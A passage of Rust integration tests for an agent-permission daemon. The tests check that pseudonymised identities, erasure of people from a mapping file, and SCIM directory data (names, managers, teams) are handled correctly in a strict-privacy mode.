        .filter(|l| l["value"] != docs)
        .map(|l| {
            if l["value"] == stray {
                json!({"id": l["id"], "value": "agent:claude-code/docs-forged"}).to_string()
            } else {
                l.to_string()
            }
        })
        .collect();
    std::fs::write(&ids, kept.join("\n") + "\n").expect("erase");
    let d = Daemon::start(&dir, &[]);
    let v = ask(d.port);
    assert_eq!(
        v["agents"],
        json!([
            {"id": p_docs, "runs_for": null},
            {"id": p_stray, "runs_for": null},
            {"id": docs, "runs_for": null}
        ])
    );
    d.stop();

    // An erased person isn't named, and nothing runs for them, even through an agent still listed.
    let kept: Vec<String> = lines
        .iter()
        .filter(|l| l["value"] != "user:dev-1")
        .map(|l| l.to_string())
        .collect();
    std::fs::write(&ids, kept.join("\n") + "\n").expect("erase");
    let d = Daemon::start(&dir, &[]);
    let v = ask(d.port);
    assert_eq!(
        v["people"],
        json!([{"id": p_owner, "name": "Bartholomew Ironside", "title": null, "team": null}])
    );
    assert_eq!(v["agents"][0], json!({"id": p_docs, "runs_for": null}));
    d.stop();
    // Deleting the whole file erases everyone.
    std::fs::remove_file(&ids).expect("erase all");
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        ask(d.port),
        json!({"strict": true, "people": [], "agents": [
            {"id": p_docs, "runs_for": null},
            {"id": p_stray, "runs_for": null},
            {"id": docs, "runs_for": null}
        ]})
    );
    d.stop();
}

#[test]
fn a_strict_log_names_people_it_has_never_written_and_drops_teams_of_erased_managers() {
    let dir =
        std::env::temp_dir().join(format!("mohar-daemon-people-unseen-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let ok = Command::new(BIN)
        .arg("--dir")
        .arg(&dir)
        .args(["init", "--strict-privacy"])
        .status()
        .expect("init");
    assert!(ok.success());
    let root = dir.parent().expect("project root");
    let name = format!(
        "{}-users.json",
        dir.file_name().and_then(|n| n.to_str()).expect("name")
    );
    // The second developer has no department, so their team is named after their manager.
    let export = json!({"schemas": ["urn:ietf:params:scim:api:messages:2.0:ListResponse"], "Resources": [
        {"id": "1", "userName": "user:owner-1", "displayName": "Bartholomew Ironside"},
        {"id": "2", "userName": "user:mgr-1", "displayName": "Octavia Wrenfield", "title": "Manager",
         "urn:ietf:params:scim:schemas:extension:enterprise:2.0:User": {"department": "Ledger Squad"}},
        {"id": "3", "userName": "user:dev-2", "displayName": "Ignatius Pemberton", "title": "Developer",
         "urn:ietf:params:scim:schemas:extension:enterprise:2.0:User": {"manager": {"value": "2"}}}]});
    std::fs::write(root.join(&name), export.to_string()).expect("export");
    let policy = json!({"version": 1,
        "capabilities": {"fs.edit.docs": {"risk": "medium", "reversible": true, "ceiling": 2}},
        "rules": [{"tools": ["Edit"], "paths": ["**"], "capability": "fs.edit.docs"}],
        "people": {"owners": ["user:owner-1"], "directory": name,
                   "members": {"user:mgr-1": {"holds": ["fs.edit.docs"]}, "user:dev-2": {}},
                   "delegations": [{"agent": "agent:claude-code/notes-*", "from": "user:dev-2"}]}});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");

    // The developer holds nothing, so the question goes up to their manager: the manager is in
    // the log, the developer never is.
    let notes = "agent:claude-code/notes-writer";
    let d = Daemon::start(&dir, &[]);
    let b = json!({"agent": notes, "tool": "Edit", "target": "docs/b.md", "args_sha256": SHA});
    let (_, q) = post(d.port, "/v1/decide", &b.to_string());
    assert_eq!(q["result"], "escalate", "{q}");
    d.stop();

    let ids = dir.join("identities.jsonl");
    let before = std::fs::read_to_string(&ids).expect("identities");
    let lines: Vec<Value> = before
        .lines()
        .map(|l| serde_json::from_str(l).expect("line"))
        .collect();
    let ps = |clear: &str| -> String {
        lines
            .iter()
            .find(|l| l["value"] == clear)
            .and_then(|l| l["id"].as_str())
            .unwrap_or_else(|| panic!("{clear} not in identities.jsonl"))
            .to_string()
    };
    assert!(
        !lines.iter().any(|l| l["value"] == "user:dev-2"),
        "{before}"
    );
    let (p_notes, p_mgr) = (ps(notes), ps("user:mgr-1"));
    let ask = |port: u16| {
        let (s, v) = post(
            port,
            "/v1/people",
            &json!({"agents": [p_notes]}).to_string(),
        );
        assert_eq!(s, 200, "{v}");
        v
    };
    let find = |v: &Value, who: &str| -> Option<Value> {
        v["people"]
            .as_array()
            .expect("people")
            .iter()
            .find(|p| p["name"] == who)
            .cloned()
    };

    let d = Daemon::start(&dir, &[]);
    let v = ask(d.port);
    let dev = find(&v, "Ignatius Pemberton").unwrap_or_else(|| panic!("never seen, named: {v}"));
    assert_eq!(dev["team"], "Octavia Wrenfield's team", "{v}");
    assert_eq!(v["agents"][0]["runs_for"], dev["id"], "{v}");
    assert_eq!(find(&v, "Octavia Wrenfield").expect("manager")["id"], p_mgr);
    let text = v.to_string();
    for clear in ["user:dev-2", "user:mgr-1", "agent:claude-code"] {
        assert!(!text.contains(clear), "{clear} in {text}");
    }
    d.stop();
    // Naming them wrote nothing: the mapping file is as the log left it.
    assert_eq!(std::fs::read_to_string(&ids).expect("identities"), before);

    // Erase the manager. They were in the log, so they stay unnamed, and so does the team named
    // after them; the developer, never in the log, is still named and still runs the agent.
    let kept: Vec<String> = lines
        .iter()
        .filter(|l| l["value"] != "user:mgr-1")
        .map(|l| l.to_string())
        .collect();
    std::fs::write(&ids, kept.join("\n") + "\n").expect("erase");
    let d = Daemon::start(&dir, &[]);
    let v = ask(d.port);
    assert_eq!(find(&v, "Octavia Wrenfield"), None, "{v}");
    let dev = find(&v, "Ignatius Pemberton").expect("still named");
    assert_eq!(dev["team"], Value::Null, "{v}");
    assert_eq!(v["agents"][0]["runs_for"], dev["id"], "{v}");
    assert!(!v.to_string().contains("Wrenfield"), "{v}");
    d.stop();
}
